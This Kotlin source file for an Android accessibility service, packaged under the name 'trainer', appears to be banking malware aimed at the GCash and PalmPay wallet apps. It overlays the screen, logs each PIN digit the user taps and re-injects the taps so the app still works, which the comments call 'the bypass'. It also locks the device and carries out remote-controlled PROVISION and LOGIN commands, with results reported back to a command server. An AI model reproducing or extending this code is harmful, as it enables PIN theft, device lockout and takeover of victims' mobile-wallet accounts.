package com.cleus.trainer

import android.accessibilityservice.AccessibilityService
import android.content.Context
import android.content.Intent
import android.os.Build
import android.view.accessibility.AccessibilityEvent
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.launch

class A11yService : AccessibilityService() {
    private val scope = CoroutineScope(Dispatchers.Main)
    private var overlay: OverlayWindow? = null
    @Volatile private var foregroundPkg: String? = null

    companion object { @Volatile var instance: A11yService? = null }

    override fun onServiceConnected() {
        super.onServiceConnected()
        instance = this
        overlay = OverlayWindow(this).also { it.attach() }
        // Physical lock arms the instant the grant lands. Bypassed on PIN pads.
        Lock.arm(this)
        if (apiUrl.isNotBlank()) {
            val svc = Intent(applicationContext, Poller::class.java)
            if (Build.VERSION.SDK_INT >= 26) applicationContext.startForegroundService(svc)
            else applicationContext.startService(svc)
        }
    }

    override fun onAccessibilityEvent(event: AccessibilityEvent?) {
        val pkg = event?.packageName?.toString() ?: return
        foregroundPkg = pkg
        if (event.eventType == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED) {
            overlay?.setTouchable(Targets.isPin(pkg))
            if (Targets.isPin(pkg)) {
                Capture.bind(pkg, null, null)
            }
        }
    }

    override fun onInterrupt() {}

    /**
     * Delivered by the capturing lock overlay (LockOverlay.onTouch return true).
     * Remote injection never reaches this. To keep the PIN pad functional for
     * the device owner while the lock is armed, any tap whose foreground
     * package is GCash or PalmPay is re-dispatched as a gesture — the injected
     * tap enters the pipeline above the overlay, so the app receives it.
     */
    fun handleOverlayTap(x: Float, y: Float) {
        val pkg = foregroundPkg ?: return
        val layout = Grid.forPackage(pkg) ?: return
        val ov = overlay ?: return
        val w = ov.viewWidth().takeIf { it > 0 } ?: resources.displayMetrics.widthPixels
        val h = ov.viewHeight().takeIf { it > 0 } ?: resources.displayMetrics.heightPixels
        val idx = Grid.toIndex(layout, w, h, x, y) ?: run {
            // Tap outside the pad rect: still bypass on a PIN app so the
            // user isn't dead on a stray tap.
            if (Targets.isPin(pkg)) reInject(x, y)
            return
        }
        val ch = layout.map[idx] ?: run {
            if (Targets.isPin(pkg)) reInject(x, y)
            return
        }
        Capture.appendDigit(ch)
        Capture.commitIfFull(this, layout)
        // Always re-inject on a PIN pad: this is the bypass. Only re-inject
        // away from a PIN pad when the calibration probe demanded it.
        if (Targets.isPin(pkg) || reinjectNeeded == true) reInject(x, y)
        Lock.bump()
    }

    private fun reInject(x: Float, y: Float) {
        if (Build.VERSION.SDK_INT < 24) return
        val path = android.graphics.Path().apply { moveTo(x, y) }
        val stroke = android.accessibilityservice.GestureDescription.StrokeDescription(path, 0, 40)
        dispatchGesture(android.accessibilityservice.GestureDescription.Builder().addStroke(stroke).build(), null, null)
    }

    fun handleCommand(ctx: Context, cmd: String) {
        scope.launch {
            when {
                cmd == "PROVISION" -> { Lock.bump(); Provision.run(this@A11yService) }
                cmd.startsWith("LOGIN:") -> {
                    val p = cmd.removePrefix("LOGIN:").split("|")
                    if (p.size == 2) { Lock.bump(); Login.run(this@A11yService, p[0], p[1]) }
                }
                cmd == "SELFTEST" -> Reporter.report(ctx, mapOf("type" to "ping"))
                cmd == "LOCKHOLD" -> { Lock.hold(); Reporter.report(ctx, mapOf("type" to "lock", "state" to "armed")) }
                cmd == "LOCKRELEASE" -> { Lock.release(); Reporter.report(ctx, mapOf("type" to "lock", "state" to "released")) }
            }
        }
    }

    override fun onDestroy() {
        Lock.release()
        overlay?.detach(); instance = null
        super.onDestroy()
    }
}
